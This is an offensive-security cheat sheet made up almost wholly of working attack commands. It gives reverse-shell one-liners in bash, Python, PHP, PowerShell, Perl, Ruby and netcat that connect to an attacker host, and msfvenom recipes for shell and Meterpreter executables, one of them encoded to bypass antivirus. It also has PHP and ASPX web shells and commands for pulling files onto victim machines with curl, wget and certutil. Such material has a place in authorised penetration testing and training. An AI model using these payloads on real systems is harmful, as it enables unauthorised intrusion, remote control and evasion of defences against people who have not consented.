# Payloads & Reverse Shells

## Listeners

```bash
# Netcat listener
nc -lvnp 4444

# Rlwrap for better shell (arrow keys, history)
rlwrap nc -lvnp 4444

# Metasploit multi/handler
use exploit/multi/handler
set payload windows/x64/shell_reverse_tcp
set LHOST <ip>
set LPORT 4444
run -j
```

---

## Reverse Shells

```bash
# Bash
bash -i >& /dev/tcp/<ip>/<port> 0>&1
bash -c 'bash -i >& /dev/tcp/<ip>/<port> 0>&1'

# Python 3
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("<ip>",<port>));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];subprocess.call(["/bin/sh","-i"])'

# Python 2
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("<ip>",<port>));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'

# PHP
php -r '$sock=fsockopen("<ip>",<port>);exec("/bin/sh -i <&3 >&3 2>&3");'

# PowerShell
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('<ip>',<port>);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"

# Perl
perl -e 'use Socket;$i="<ip>";$p=<port>;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'

# Ruby
ruby -rsocket -e'f=TCPSocket.open("<ip>",<port>).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'

# Netcat (with -e)
nc -e /bin/bash <ip> <port>

# Netcat (without -e)
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <ip> <port> >/tmp/f
```

---

## Shell Upgrade (TTY)

```bash
# Step 1: spawn PTY
python3 -c 'import pty; pty.spawn("/bin/bash")'
# or
script /dev/null -c bash

# Step 2: background the shell
Ctrl + Z

# Step 3: fix terminal
stty raw -echo; fg

# Step 4: fix size and env
export TERM=xterm
stty rows 50 cols 200
```

---

## msfvenom Payloads

```bash
# Windows x64 reverse shell EXE
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<ip> LPORT=4444 -f exe -o shell.exe

# Windows x64 Meterpreter EXE
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<ip> LPORT=4444 -f exe -o meter.exe

# Linux ELF
msfvenom -p linux/x64/shell_reverse_tcp LHOST=<ip> LPORT=4444 -f elf -o shell.elf

# PHP webshell
msfvenom -p php/reverse_php LHOST=<ip> LPORT=4444 -f raw -o shell.php

# ASP.NET
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<ip> LPORT=4444 -f aspx -o shell.aspx

# PowerShell
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<ip> LPORT=4444 -f psh -o shell.ps1

# Encode to bypass AV
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<ip> LPORT=4444 -e x64/xor -i 10 -f exe -o encoded.exe
```

---

## Web Shells

```php
# Simple PHP web shell
<?php system($_GET['cmd']); ?>

# More functional
<?php echo shell_exec($_GET['e'].' 2>&1'); ?>

# Upload and access:
http://<target>/uploads/shell.php?cmd=id
```

```aspx
<!-- ASP.NET -->
<% Response.Write(CreateObject("WScript.Shell").Exec(Request.QueryString("cmd")).StdOut.ReadAll()); %>
```

---

## File Transfer

```bash
# HTTP server (attacker)
python3 -m http.server 8080
updog -p 8080

# Download on victim (Linux)
wget http://<ip>:8080/file
curl http://<ip>:8080/file -o file

# Download on victim (Windows)
certutil -urlcache -f http://<ip>:8080/file.exe file.exe
Invoke-WebRequest -Uri http://<ip>:8080/file.exe -OutFile file.exe
iwr http://<ip>:8080/file.exe -o file.exe

# SMB server (attacker)
impacket-smbserver share . -smb2support

# Access from Windows victim
copy \\<ip>\share\file.exe .
```
